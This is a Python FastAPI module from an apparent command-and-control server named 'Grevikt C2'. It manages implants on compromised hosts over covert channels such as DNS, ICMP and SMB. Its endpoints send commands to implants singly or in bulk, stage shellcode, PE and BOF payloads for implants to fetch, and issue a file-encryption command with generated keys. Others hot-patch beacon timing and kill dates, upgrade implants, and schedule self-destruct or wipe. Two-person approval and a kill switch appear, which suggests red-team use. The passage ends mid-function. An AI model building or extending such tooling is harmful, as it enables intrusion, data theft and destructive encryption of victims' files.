import asyncio
import os
import secrets
import shutil
import time
import uuid
from datetime import datetime

from fastapi import APIRouter, HTTPException, Request, UploadFile, File, Form
from fastapi.responses import JSONResponse, Response
from pydantic import BaseModel

from ..state import (
    shell_sessions, http_sessions_rev, http_pending_cmds, exfil_pending_cmds,
    http_shell_inputs, http_shell_outputs, broadcast_live,
    get_request_user_id, get_request_user, is_admin, encrypt_keys,
    loader_pending, seal_session_keys, close_session, get_exfil_dir,
)
from .. import approvals
from .. import killswitch
from .. import database as db
from ..audit import log_action
from ..permissions import is_command_allowed, check_feature_permission


def _queue_exfil_cmd(session_id: str, cmd_str: str) -> None:
    """Queue a command for an exfil session.

    The implant reads <<<CMD:...>>> frames from its own exfil socket, and that
    socket is often closed between reports. A direct write is then lost, so the
    exfil listener sends the queued command on the next live frame.
    """
    exfil_pending_cmds.setdefault(session_id, []).append(cmd_str)

# Sessions that report over a relay transport (HTTP/HTTPS/WS/ICMP/DNS/SMB/deaddrop/SaaS).
# They all poll the server, so commands go into the HTTP pending queue, never a socket.
_RELAY_VIAS = {"http", "https", "ws", "wss", "icmp", "dns", "smb", "deaddrop", "saas"}


def _is_relay_session(session_id: str, via: str) -> bool:
    return (via or "") in _RELAY_VIAS or session_id in http_sessions_rev


REMOTE_DESKTOP_COMMANDS = {"rdp", "vnc", "remote_desktop", "screen_share"}


async def _check_cmd_perms(request: Request, cmd: str):
    if is_admin(request):
        return
    user_id = get_request_user_id(request)
    perms = await db.get_user_permissions(user_id)
    if not is_command_allowed(perms, cmd):
        if not perms.get("can_send_commands", True):
            raise HTTPException(403, "Command sending is disabled for your account")
        raise HTTPException(403, f"Command '{cmd}' is blocked by your permissions")
    if cmd in REMOTE_DESKTOP_COMMANDS and not check_feature_permission(perms, "remote_desktop"):
        raise HTTPException(403, "Remote desktop access is disabled for your account")

async def _campaign_ok(campaign_id: str | None, request: Request) -> bool:
    """True when the caller may touch a session in this campaign.

    A session with no campaign is open to its owner, as before. A session in a
    campaign is open to admins and to the campaign's members only.
    """
    if is_admin(request) or not campaign_id:
        return True
    uid = get_request_user_id(request)
    if not uid:
        return False
    return await db.is_campaign_member(campaign_id, uid)


def _guard_switch(campaign_id: str | None) -> None:
    """Refuse the request when a stop switch covers this campaign."""
    try:
        killswitch.guard(campaign_id)
    except killswitch.SwitchOn as e:
        raise HTTPException(423, str(e))


def _operator_name(request: Request) -> str:
    user = get_request_user(request) or {}
    return user.get("username") or user.get("email") or "unknown"


async def _check_two_person(session_id: str, cmd: str, arg: str,
                            approval_id: str, request: Request):
    """Two-person rule for destructive commands.

    Returns None when the command may go out now. Returns the 202 body when the
    command was held for a second operator.
    """
    if not approvals.requires_approval(cmd):
        return None
    uid = get_request_user_id(request) or ""
    if approval_id:
        try:
            approvals.consume(approval_id, session_id, cmd, arg, uid)
        except ValueError as e:
            raise HTTPException(409, f"Approval rejected: {e}")
        await log_action(uid or "anonymous", "approval_used",
                         {"approval_id": approval_id, "cmd": cmd, "arg": arg},
                         session_id=session_id)
        return None
    appr = approvals.request_approval(session_id, cmd, arg, uid, _operator_name(request))
    await log_action(uid or "anonymous", "approval_requested",
                     {"approval_id": appr.id, "cmd": cmd, "arg": arg},
                     session_id=session_id)
    return {
        "approval_required": True,
        "approval_id": appr.id,
        "session": session_id,
        "cmd": cmd,
        "arg": arg,
        "status": appr.status,
        "expires_at": int(appr.expires_at),
        "message": "Held: a second operator must approve this command",
    }


router = APIRouter()


async def _authorize_session(session_id: str, request: Request) -> dict | None:
    """Verify the caller can access this session (active or inactive). Returns DB row for
    inactive sessions, None for active (use shell_sessions directly). Raises 404 if unauthorized."""
    user_id = get_request_user_id(request)
    admin = is_admin(request)
    session = shell_sessions.get(session_id)
    if session is not None:
        if not admin and getattr(session, "user_id", None) != user_id:
            raise HTTPException(404, "Session not found")
        # Campaign membership check for active sessions
        camp_id = getattr(session, "campaign_id", None)
        if not admin and camp_id:
            role = await db.get_campaign_member_role(camp_id, user_id)
            if role is None:
                raise HTTPException(404, "Session not found")
        return None
    row = await db.get_session_by_id(session_id)
    if row is None:
        raise HTTPException(404, "Session not found")
    if not admin and row.get("user_id") != user_id:
        raise HTTPException(404, "Session not found")
    # Campaign membership check for DB sessions
    camp_id = row.get("campaign_id")
    if not admin and camp_id:
        role = await db.get_campaign_member_role(camp_id, user_id)
        if role is None:
            raise HTTPException(404, "Session not found")
    return row


class CommandRequest(BaseModel):
    cmd: str
    arg: str = ""
    approval_id: str = ""


class BulkCommandRequest(BaseModel):
    session_ids: list[str] = []
    filter_tag: str = ""
    filter_os: str = ""
    cmd: str
    arg: str = ""
    approval_id: str = ""


@router.post("/api/sessions/bulk/command")
async def bulk_command(req: BulkCommandRequest, request: Request):
    user_id = get_request_user_id(request)
    admin = is_admin(request)
    cmd = req.cmd.strip()
    if not cmd or not cmd.replace("_", "").isalpha():
        raise HTTPException(400, "Invalid command name")
    arg = req.arg.strip() if req.arg else ""

    if not admin:
        perms = await db.get_user_permissions(user_id)
        if not check_feature_permission(perms, "bulk_commands"):
            raise HTTPException(403, "Bulk commands are disabled for your account")
    await _check_cmd_perms(request, cmd)

    blocked = await _check_two_person(approvals.BULK_TARGET, cmd, arg,
                                      req.approval_id, request)
    if blocked:
        return JSONResponse(status_code=202, content=blocked)

    cmd_str = f"{cmd}:{arg}" if arg else cmd

    targets = []
    if req.session_ids:
        for sid in req.session_ids:
            session = shell_sessions.get(sid)
            if not session:
                continue
            if not (admin or getattr(session, "user_id", None) == user_id):
                continue
            if not await _campaign_ok(getattr(session, "campaign_id", None), request):
                continue
            targets.append((sid, session))
    else:
        for sid, session in shell_sessions.items():
            if not admin and getattr(session, "user_id", None) != user_id:
                continue
            if not await _campaign_ok(getattr(session, "campaign_id", None), request):
                continue
            if req.filter_os:
                os_type = getattr(session, "os_type", "")
                if req.filter_os.lower() not in (os_type or "").lower():
                    continue
            if req.filter_tag:
                tags = await db.get_session_tags(sid)
                tag_names = [t.get("tag", "") for t in tags] if isinstance(tags, list) else []
                if req.filter_tag not in tag_names:
                    continue
            targets.append((sid, session))

    results = []
    for sid, session in targets:
        if killswitch.is_blocked(getattr(session, "campaign_id", None)):
            results.append({"session": sid, "ok": False, "error": "stop switch is on"})
            continue
        via = getattr(session, "via", "shell")
        try:
            if _is_relay_session(sid, via):
                raw_sid = http_sessions_rev.get(sid)
                if raw_sid:
                    prev = http_pending_cmds.get(raw_sid, "")
                    http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
            elif via == "exfil":
                # Queued; the exfil listener sends it on the next live frame.
                exfil_pending_cmds.setdefault(sid, []).append(cmd_str)
            else:
                payload = f"\x01C2:{cmd_str}\n".encode()
                session.writer.write(payload)
                await session.writer.drain()
            await db.record_session_command(sid, user_id or "anonymous", cmd, arg)
            results.append({"session": sid, "ok": True})
        except Exception as e:
            results.append({"session": sid, "ok": False, "error": str(e)})

    await log_action(user_id or "anonymous", "bulk_command",
                     {"cmd": cmd, "arg": arg, "count": len(targets)})
    return {"sent": len(targets), "results": results}


class CleanupRequest(BaseModel):
    session_ids: list[str] = []
    filter_tag: str = ""
    filter_os: str = ""
    stagger_seconds: int = 30
    wipe: bool = False
    approval_id: str = ""


_cleanup_tasks: dict[str, dict] = {}


@router.post("/api/cleanup/schedule")
async def schedule_cleanup(req: CleanupRequest, request: Request):
    user_id = get_request_user_id(request)
    admin = is_admin(request)

    targets = []
    if req.session_ids:
        for sid in req.session_ids:
            session = shell_sessions.get(sid)
            if session and (admin or getattr(session, "user_id", None) == user_id):
                targets.append(sid)
    else:
        for sid, session in shell_sessions.items():
            if not admin and getattr(session, "user_id", None) != user_id:
                continue
            if req.filter_os:
                os_type = getattr(session, "os_type", "")
                if req.filter_os.lower() not in (os_type or "").lower():
                    continue
            targets.append(sid)

    if not targets:
        raise HTTPException(400, "No matching sessions")

    cmd_name = "selfdestruct"
    cmd_arg = "wipe" if req.wipe else ""
    blocked = await _check_two_person(approvals.BULK_TARGET, cmd_name, cmd_arg,
                                      req.approval_id, request)
    if blocked:
        return JSONResponse(status_code=202, content=blocked)

    cleanup_id = uuid.uuid4().hex[:12]
    stagger = max(5, req.stagger_seconds)

    async def _run_cleanup():
        results = []
        for i, sid in enumerate(targets):
            if i > 0:
                await asyncio.sleep(stagger)
            session = shell_sessions.get(sid)
            if not session:
                results.append({"session": sid, "ok": False, "error": "gone"})
                continue
            if killswitch.is_blocked(getattr(session, "campaign_id", None)):
                results.append({"session": sid, "ok": False, "error": "stop switch is on"})
                continue
            cmd_str = "selfdestruct:wipe" if req.wipe else "selfdestruct"
            via = getattr(session, "via", "shell")
            try:
                if _is_relay_session(sid, via):
                    raw_sid = http_sessions_rev.get(sid)
                    if raw_sid:
                        prev = http_pending_cmds.get(raw_sid, "")
                        http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                elif via == "exfil":
                    _queue_exfil_cmd(sid, cmd_str)
                else:
                    session.writer.write(f"\x01C2:{cmd_str}\n".encode())
                    await session.writer.drain()
                results.append({"session": sid, "ok": True})
            except Exception as e:
                results.append({"session": sid, "ok": False, "error": str(e)})
        _cleanup_tasks[cleanup_id]["status"] = "done"
        _cleanup_tasks[cleanup_id]["results"] = results

    _cleanup_tasks[cleanup_id] = {
        "id": cleanup_id,
        "status": "running",
        "targets": targets,
        "stagger": stagger,
        "wipe": req.wipe,
        "started_by": user_id,
        "results": [],
    }
    asyncio.create_task(_run_cleanup())
    await log_action(user_id or "anonymous", "cleanup_schedule",
                     {"cleanup_id": cleanup_id, "count": len(targets), "stagger": stagger, "wipe": req.wipe})
    return {"cleanup_id": cleanup_id, "targets": len(targets), "stagger": stagger, "estimated_seconds": stagger * len(targets)}


@router.get("/api/cleanup/{cleanup_id}")
async def cleanup_status(cleanup_id: str, request: Request):
    task = _cleanup_tasks.get(cleanup_id)
    if not task:
        raise HTTPException(404, "Cleanup not found")
    return task


@router.delete("/api/cleanup/{cleanup_id}")
async def cancel_cleanup(cleanup_id: str, request: Request):
    task = _cleanup_tasks.get(cleanup_id)
    if not task:
        raise HTTPException(404, "Cleanup not found")
    task["status"] = "cancelled"
    return {"ok": True}


@router.get("/api/cleanup")
async def list_cleanups(request: Request):
    return list(_cleanup_tasks.values())



@router.get("/api/gates/health")
async def gates_health(request: Request):
    from ..gate_monitor import get_gate_health
    return get_gate_health()


@router.get("/api/topology")
async def get_topology(request: Request):
    from ..gate_monitor import get_gate_health

    user_id = get_request_user_id(request)
    admin   = is_admin(request)
    _now    = int(time.time())
    HTTP_ACTIVE_THRESHOLD = 30

    # ── Gates ────────────────────────────────────────────────────────────────
    all_gates = await db.get_all_gates()
    gate_health = get_gate_health()

    gates_out = []
    for g in all_gates:
        if not admin and g.get("user_id") != user_id:
            continue
        health = gate_health.get(g["id"], {})
        gates_out.append({
            "id":            g["id"],
            "name":          g.get("name", ""),
            "last_seen":     g.get("last_seen") or 0,
            "health":        health.get("status", "unknown"),
            "health_score":  health.get("score", 0),
            "alerts":        health.get("alerts", []),
            "session_count": 0,   # filled in below
        })
    gates_by_id = {g["id"]: g for g in gates_out}

    # ── Sessions ─────────────────────────────────────────────────────────────
    # In-memory active sessions
    active_ids = set()
    sessions_out = []

    for s in shell_sessions.values():
        if not admin and getattr(s, "user_id", None) != user_id:
            continue
        last_seen = getattr(s, "last_seen", s.connected_at)
        if getattr(s, "via", "") == "http" and (_now - last_seen) >= HTTP_ACTIVE_THRESHOLD:
            continue
        active_ids.add(s.id)
        sessions_out.append({
            "id":               s.id,
            "addr":             s.addr,
            "hostname":         getattr(s, "hostname", "") or "",
            "os_type":          getattr(s, "os_type", "") or "",
            "transport_via":    getattr(s, "via", "shell"),
            "gate_id":          getattr(s, "gate_id", None),
            "parent_session_id": getattr(s, "parent_session_id", None),
            "connected_at":     s.connected_at,
            "last_seen":        last_seen,
            "active":           True,
        })

    # DB sessions (inactive + any the in-memory scan missed)
    db_rows = await db.get_db_sessions(user_id=user_id, admin=admin)
    for row in db_rows:
        if row["id"] in active_ids:
            # Patch gate_id into in-memory entry if not already set
            for se in sessions_out:
                if se["id"] == row["id"] and not se.get("gate_id"):
                    se["gate_id"] = row.get("gate_id")
            continue
        via       = row.get("transport_via", "")
        last_seen = row.get("last_seen", 0)
        is_active = via in _RELAY_VIAS and (_now - last_seen) < HTTP_ACTIVE_THRESHOLD
        if row.get("disconnected_at") is None and not is_active:
            continue  # skip genuinely orphaned rows
        sessions_out.append({
            "id":               row["id"],
            "addr":             row.get("addr", ""),
            "hostname":         row.get("hostname", "") or "",
            "os_type":          row.get("os_type", "") or "",
            "transport_via":    via,
            "gate_id":          row.get("gate_id"),
            "parent_session_id": row.get("parent_session_id"),
            "connected_at":     row.get("connected_at", 0),
            "last_seen":        last_seen,
            "active":           is_active or row.get("disconnected_at") is None,
        })

    # ── Count sessions per gate ───────────────────────────────────────────────
    for se in sessions_out:
        gid = se.get("gate_id")
        if gid and gid in gates_by_id:
            gates_by_id[gid]["session_count"] += 1

    # ── Edges ─────────────────────────────────────────────────────────────────
    edges = []
    for g in gates_out:
        edges.append({"from": g["id"], "to": "c2"})
    for se in sessions_out:
        gid = se.get("gate_id")
        if gid:
            edges.append({"from": se["id"], "to": gid, "transport": se["transport_via"]})
        else:
            edges.append({"from": se["id"], "to": "c2",  "transport": se["transport_via"]})

    return {
        "c2":      {"id": "c2", "label": "Grevikt C2", "type": "c2"},
        "gates":   gates_out,
        "sessions": sessions_out,
        "edges":   edges,
    }


@router.post("/api/gates/health/check")
async def gates_health_check(request: Request):
    from ..gate_monitor import check_all_gates
    asyncio.create_task(check_all_gates())
    return {"ok": True, "message": "Gate health check started"}


@router.delete("/api/sessions")
async def delete_inactive_sessions(request: Request, inactive: bool = False):
    if not inactive:
        raise HTTPException(400, "Pass ?inactive=1 to confirm bulk delete")
    user_id = get_request_user_id(request)
    admin = is_admin(request)
    db_rows = await db.get_db_sessions(user_id=user_id, admin=admin)
    deleted = []
    for row in db_rows:
        sid = row["id"]
        if row.get("disconnected_at") is None:
            continue
        if sid in shell_sessions:
            continue
        exfil_path = get_exfil_dir() / sid
        if exfil_path.exists():
            shutil.rmtree(exfil_path, ignore_errors=True)
        await db.delete_session(sid)
        deleted.append(sid)
    await log_action(user_id or "anonymous", "sessions_bulk_delete_inactive",
                     {"count": len(deleted)})
    return {"deleted": len(deleted), "ids": deleted}


@router.get("/api/sessions")
async def list_sessions(request: Request):
    user_id = get_request_user_id(request)
    admin = is_admin(request)

    HTTP_ACTIVE_THRESHOLD = 30  # 30s — session is dead if no poll in this window (beacon=500ms)
    _now = int(time.time())

    active_ids = set()
    result = []
    camps: dict[str, str] = {}
    for s in shell_sessions.values():
        if not admin and getattr(s, "user_id", None) != user_id:
            continue
        if getattr(s, "campaign_id", None):
            camps[s.id] = s.campaign_id
        last_seen_val = getattr(s, "last_seen", s.connected_at)
        # HTTP sessions are stateless pollers — treat as inactive if poll window expired
        if getattr(s, "via", "") == "http" and (_now - last_seen_val) >= HTTP_ACTIVE_THRESHOLD:
            continue
        active_ids.add(s.id)
        result.append({
            "id": s.id,
            "addr": s.addr,
            "connected_at": s.connected_at,
            "last_seen": last_seen_val,
            "via": getattr(s, "via", "shell"),
            "os": getattr(s, "os_type", "") or ("android" if s.id.endswith("_android") else "desktop"),
            "campaign_id": getattr(s, "campaign_id", None),
            "active": True,
        })

    db_rows = await db.get_db_sessions(user_id=user_id, admin=admin)
    now = _now
    for row in db_rows:
        if row["id"] in active_ids:
            continue
        if row.get("campaign_id"):
            camps[row["id"]] = row["campaign_id"]
        via = row.get("transport_via", "")
        last_seen = row.get("last_seen", 0)
        spoke_id = row.get("spoke_id") or None

        # Remote (spoke) sessions: active while their spoke is connected
        if spoke_id and row.get("disconnected_at") is None:
            from .. import spoke_hub as _sh
            is_active = _sh.connected_spokes.get(spoke_id) is not None
            result.append({
                "id": row["id"],
                "addr": row.get("addr", ""),
                "connected_at": row.get("connected_at", 0),
                "last_seen": last_seen,
                "via": "remote",
                "os": row.get("os_type", "") or "",
                "hostname": row.get("hostname", "") or "",
                "spoke_id": spoke_id,
                "active": is_active,
            })
            active_ids.add(row["id"])
            continue

        # HTTP/polling sessions: treat as active if recently polled even if not
        # in shell_sessions (survives server restart, orphaned-mapping recovery)
        if via in _RELAY_VIAS and (now - last_seen) < HTTP_ACTIVE_THRESHOLD:
            result.append({
                "id": row["id"],
                "addr": row.get("addr", ""),
                "connected_at": row.get("connected_at", 0),
                "last_seen": last_seen,
                "via": via,
                "os": row.get("os_type", "") or "",
                "active": True,
            })
            active_ids.add(row["id"])
            continue
        if row.get("disconnected_at") is None:
            continue
        result.append({
            "id": row["id"],
            "addr": row.get("addr", ""),
            "connected_at": row.get("connected_at", 0),
            "last_seen": last_seen,
            "via": via,
            "os": row.get("os_type", "") or "",
            "spoke_id": spoke_id,
            "active": False,
            "disconnected_at": row.get("disconnected_at"),
        })

    result.sort(key=lambda s: s.get("last_seen", 0), reverse=True)
    # Campaign access list: a session inside a campaign is visible only to that
    # campaign's members. Sessions with no campaign keep the old rule.
    if not admin and user_id:
        allowed = {c["id"] for c in await db.list_campaigns_for_user(user_id)}
        result = [r for r in result
                  if not camps.get(r["id"]) or camps[r["id"]] in allowed]

    return result


@router.post("/api/sessions/{session_id}/command")
async def send_command(session_id: str, req: CommandRequest, request: Request):
    session = shell_sessions.get(session_id)
    user_id = get_request_user_id(request)

    # Remote (spoke) session — route command through spoke hub
    if session is None:
        db_row = await db.get_session_by_id(session_id)
        if db_row and db_row.get("spoke_id") and db_row.get("disconnected_at") is None:
            spoke_id = db_row["spoke_id"]
            if not is_admin(request) and db_row.get("user_id") != user_id:
                raise HTTPException(404, "Session not found")
            cmd = req.cmd.strip()
            arg = req.arg.strip() if req.arg else ""
            await _check_cmd_perms(request, cmd)
            await db.record_session_command(session_id, user_id or "anonymous", cmd, arg)
            from .. import spoke_hub as _sh
            ok = await _sh.send_command(spoke_id, session_id, cmd, arg)
            if not ok:
                raise HTTPException(503, "Spoke offline — cannot deliver command")
            return {"sent": cmd, "arg": arg, "session": session_id, "via": "remote", "spoke_id": spoke_id}
        raise HTTPException(404, "Session not found")

    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    lock = await db.get_session_lock(session_id)
    if lock and lock.get("user_id") and lock["user_id"] != user_id and not is_admin(request):
        raise HTTPException(423, f"Session locked by {lock.get('username', 'another operator')}")
    if not await _campaign_ok(getattr(session, "campaign_id", None), request):
        raise HTTPException(404, "Session not found")
    _guard_switch(getattr(session, "campaign_id", None))
    cmd = req.cmd.strip()
    if not cmd or not cmd.replace("_", "").isalpha():
        raise HTTPException(400, "Invalid command name")
    arg = req.arg.strip() if req.arg else ""

    await _check_cmd_perms(request, cmd)

    blocked = await _check_two_person(session_id, cmd, arg, req.approval_id, request)
    if blocked:
        return JSONResponse(status_code=202, content=blocked)

    enc_key_hex = None
    if cmd == "encrypt" and arg:
        enc_key = secrets.token_bytes(32)
        enc_key_hex = enc_key.hex()
        arg = f"{enc_key_hex}|{arg}"
        encrypt_keys.setdefault(session_id, []).append({
            "key": enc_key_hex,
            "target": req.arg.strip(),
            "ts": datetime.utcnow().isoformat(),
        })

    cmd_str = f"{cmd}:{arg}" if arg else cmd
    hist = getattr(session, 'cmd_history', None)
    if hist is not None:
        hist.append(cmd_str)
        if len(hist) > 50:
            del hist[:-50]
    await log_action(user_id or "anonymous", "session_command",
                     {"session_id": session_id, "cmd": cmd}, session_id=session_id)
    await db.record_session_command(session_id, user_id or "anonymous", cmd, arg)
    via = getattr(session, 'via', 'shell')
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        print(f"[cmd] folder={session_id} raw_sid={sid} cmd={cmd_str}")
        if sid:
            prev = http_pending_cmds.get(sid, "")
            http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
            print(f"[cmd] enqueued → http_pending_cmds[{sid}] = {http_pending_cmds[sid]!r}")
            if cmd == "shell":
                http_shell_inputs[sid] = []
                old_q = http_shell_outputs.get(sid)
                if old_q is not None:
                    try:
                        old_q.put_nowait(None)
                    except Exception:
                        pass
                http_shell_outputs[sid] = asyncio.Queue()
                await broadcast_live({
                    "type": "shell_ready",
                    "id": session_id,
                    "addr": session.addr,
                })
        resp = {"sent": cmd, "arg": req.arg.strip() if req.arg else "", "session": session_id, "via": "http"}
        if enc_key_hex:
            resp["encrypt_key"] = enc_key_hex
        return resp
    elif via == 'exfil':
        # The implant reads <<<CMD:...>>> frames from its own exfil socket. That
        # socket is often closed between reports, so a direct write is lost.
        # Queue the command; the exfil listener sends it on the next live frame.
        exfil_pending_cmds.setdefault(session_id, []).append(cmd_str)
        print(f"[cmd] exfil queue[{session_id}] += {cmd_str!r}")
        if cmd == "shell":
            # Reset the shell output queue so WS gets a fresh stream
            if session.shell_output_queue is not None:
                try:
                    session.shell_output_queue.put_nowait(None)
                except Exception:
                    pass
            session.shell_output_queue = asyncio.Queue()
            await broadcast_live({"type": "shell_ready", "id": session_id, "addr": session.addr})
        resp = {"sent": cmd, "arg": req.arg.strip() if req.arg else "", "session": session_id, "via": "exfil"}
        if enc_key_hex:
            resp["encrypt_key"] = enc_key_hex
        return resp
    else:
        # ShellSession: TCP connection IS the shell — 'shell' command means "open WS to it"
        if cmd == "shell":
            await broadcast_live({
                "type": "shell_ready",
                "id": session_id,
                "addr": session.addr,
            })
            resp = {"sent": cmd, "arg": req.arg.strip() if req.arg else "", "session": session_id, "via": via}
            return resp
        payload = f"\x01C2:{cmd_str}\n".encode()
    try:
        session.writer.write(payload)
        await session.writer.drain()
    except (ConnectionResetError, BrokenPipeError, OSError) as e:
        raise HTTPException(503, f"Session connection lost: {e}")
    resp = {"sent": cmd, "arg": req.arg.strip() if req.arg else "", "session": session_id, "via": via}
    if enc_key_hex:
        resp["encrypt_key"] = enc_key_hex
    return resp


@router.get("/api/approvals")
async def list_approvals(request: Request, status: str = "pending", session_id: str = ""):
    """Pending two-person approvals, for the second operator to see."""
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    return [a.public() for a in approvals.list_approvals(status, session_id)]


@router.post("/api/approvals/{approval_id}/approve")
async def approve_destructive(approval_id: str, request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    try:
        appr = approvals.approve(approval_id, uid, _operator_name(request))
    except ValueError as e:
        raise HTTPException(409, str(e))
    await log_action(uid, "approval_granted",
                     {"approval_id": appr.id, "cmd": appr.cmd, "arg": appr.arg},
                     session_id=appr.session_id)
    return appr.public()


@router.post("/api/approvals/{approval_id}/deny")
async def deny_destructive(approval_id: str, request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    try:
        appr = approvals.deny(approval_id, uid, _operator_name(request))
    except ValueError as e:
        raise HTTPException(409, str(e))
    await log_action(uid, "approval_denied",
                     {"approval_id": appr.id, "cmd": appr.cmd, "arg": appr.arg},
                     session_id=appr.session_id)
    return appr.public()


LOADER_TYPES = {"bof", "pe", "shellcode", "dotnet"}


@router.post("/api/sessions/{session_id}/load")
async def execute_load(session_id: str, request: Request,
                       payload_file: UploadFile = File(...),
                       loader_type: str = Form("bof"),
                       args: str = Form("")):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    _guard_switch(getattr(session, "campaign_id", None))

    if loader_type not in LOADER_TYPES:
        raise HTTPException(400, f"Invalid type. Must be one of: {', '.join(sorted(LOADER_TYPES))}")

    data = await payload_file.read()
    if not data or len(data) < 4:
        raise HTTPException(400, "Invalid payload file")
    if len(data) > 8 * 1024 * 1024:
        raise HTTPException(400, "Payload too large (max 8MB)")

    load_id = uuid.uuid4().hex
    raw_sid = http_sessions_rev.get(session_id, "")
    loader_pending[load_id] = (data, raw_sid)

    cmd_arg = f"{loader_type}:{load_id}"
    if args:
        cmd_arg += f"|{args}"
    cmd_str = f"load:{cmd_arg}"

    via = getattr(session, "via", "shell")
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        if sid:
            prev = http_pending_cmds.get(sid, "")
            http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
        return {"sent": "load", "type": loader_type, "session": session_id,
                "via": "http", "size": len(data), "filename": payload_file.filename}
    elif via == "exfil":
        _queue_exfil_cmd(session_id, cmd_str)
        return {"sent": "load", "type": loader_type, "session": session_id,
                "via": "exfil", "size": len(data), "filename": payload_file.filename}
    else:
        payload = f"\x01C2:{cmd_str}\n".encode()

    try:
        session.writer.write(payload)
        await session.writer.drain()
    except (ConnectionResetError, BrokenPipeError, OSError) as e:
        loader_pending.pop(load_id, None)
        raise HTTPException(503, f"Session connection lost: {e}")
    except Exception as e:
        loader_pending.pop(load_id, None)
        raise

    return {"sent": "load", "type": loader_type, "session": session_id,
            "via": via, "size": len(data), "filename": payload_file.filename}


@router.get("/api/loader/fetch/{load_id}")
async def fetch_loader_payload(load_id: str):
    entry = loader_pending.pop(load_id, None)
    if entry is None:
        raise HTTPException(404, "Not found")
    data, raw_sid = entry
    sk = seal_session_keys.get(raw_sid) if raw_sid else None
    if sk:
        from cryptography.hazmat.primitives.ciphers import Cipher as _Ci, algorithms as _alg, modes as _mo
        from cryptography.hazmat.primitives.padding import PKCS7 as _P7
        iv = os.urandom(16)
        padder = _P7(128).padder()
        padded = padder.update(data) + padder.finalize()
        enc = _Ci(_alg.AES(sk), _mo.CBC(iv)).encryptor()
        ct = enc.update(padded) + enc.finalize()
        return Response(content=iv + ct, media_type="application/octet-stream",
                        headers={"X-Seal": "1"})
    return Response(content=data, media_type="application/octet-stream")


@router.get("/api/sessions/{session_id}/encrypt_keys")
async def list_encrypt_keys(session_id: str, request: Request):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    return encrypt_keys.get(session_id, [])


# ── Hot-Patch ──

class PatchBody(BaseModel):
    sleep: int | None = None
    jitter: int | None = None
    host: str | None = None
    port: int | None = None
    http_port: int | None = None
    kill_date: int | None = None


@router.post("/api/sessions/{session_id}/patch")
async def patch_config(session_id: str, body: PatchBody, request: Request):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    lock = await db.get_session_lock(session_id)
    if lock and lock.get("user_id") and lock["user_id"] != user_id and not is_admin(request):
        raise HTTPException(423, f"Session locked by {lock.get('username', 'another operator')}")
    _guard_switch(getattr(session, "campaign_id", None))

    parts = []
    if body.sleep is not None:
        if body.sleep < 100 or body.sleep > 86400000:
            raise HTTPException(400, "sleep must be 100-86400000 ms")
        parts.append(f"sleep={body.sleep}")
    if body.jitter is not None:
        if body.jitter < 0 or body.jitter > 90:
            raise HTTPException(400, "jitter must be 0-90")
        parts.append(f"jitter={body.jitter}")
    if body.host is not None:
        h = body.host.strip()
        if not h or len(h) > 250:
            raise HTTPException(400, "invalid host")
        parts.append(f"host={h}")
    if body.port is not None:
        if body.port < 1 or body.port > 65535:
            raise HTTPException(400, "port must be 1-65535")
        parts.append(f"port={body.port}")
    if body.http_port is not None:
        if body.http_port < 1 or body.http_port > 65535:
            raise HTTPException(400, "http_port must be 1-65535")
        parts.append(f"http_port={body.http_port}")
    if body.kill_date is not None:
        parts.append(f"kill_date={body.kill_date}")

    if not parts:
        raise HTTPException(400, "No patch fields provided")

    patch_str = ",".join(parts)
    cmd_str = f"patch:{patch_str}"
    await log_action(user_id or "anonymous", "session_patch",
                     {"session_id": session_id, "patch": patch_str}, session_id=session_id)

    via = getattr(session, 'via', 'shell')
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        if sid:
            prev = http_pending_cmds.get(sid, "")
            http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
    elif via == 'exfil':
        _queue_exfil_cmd(session_id, cmd_str)
    else:
        payload = f"\x01C2:{cmd_str}\n".encode()
        session.writer.write(payload)
        await session.writer.drain()

    return {"patched": parts, "session": session_id}


class UpgradeBody(BaseModel):
    build_id: str


@router.post("/api/sessions/{session_id}/upgrade")
async def upgrade_implant(session_id: str, body: UpgradeBody, request: Request):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    if not is_admin(request):
        perms = await db.get_user_permissions(user_id)
        if not check_feature_permission(perms, "upgrade_sessions"):
            raise HTTPException(403, "Session upgrades are disabled for your account")
    _guard_switch(getattr(session, "campaign_id", None))
    lock = await db.get_session_lock(session_id)
    if lock and lock.get("user_id") and lock["user_id"] != user_id and not is_admin(request):
        raise HTTPException(423, f"Session locked by {lock.get('username', 'another operator')}")

    build = await db.get_build_by_id(body.build_id)
    if not build:
        raise HTTPException(404, "Build not found")

    from ..codegen.constants import get_output_dir as _god
    build_dir = _god() / body.build_id
    session_os = getattr(session, "os_type", "windows") or "windows"
    is_linux = session_os == "linux"

    binary = None
    if build_dir.exists():
        for f in build_dir.iterdir():
            if not f.is_file():
                continue
            if is_linux and f.suffix == "" and not f.name.startswith("."):
                binary = f
                break
            elif not is_linux and f.suffix == ".exe":
                binary = f
                break

    if not binary or not binary.exists():
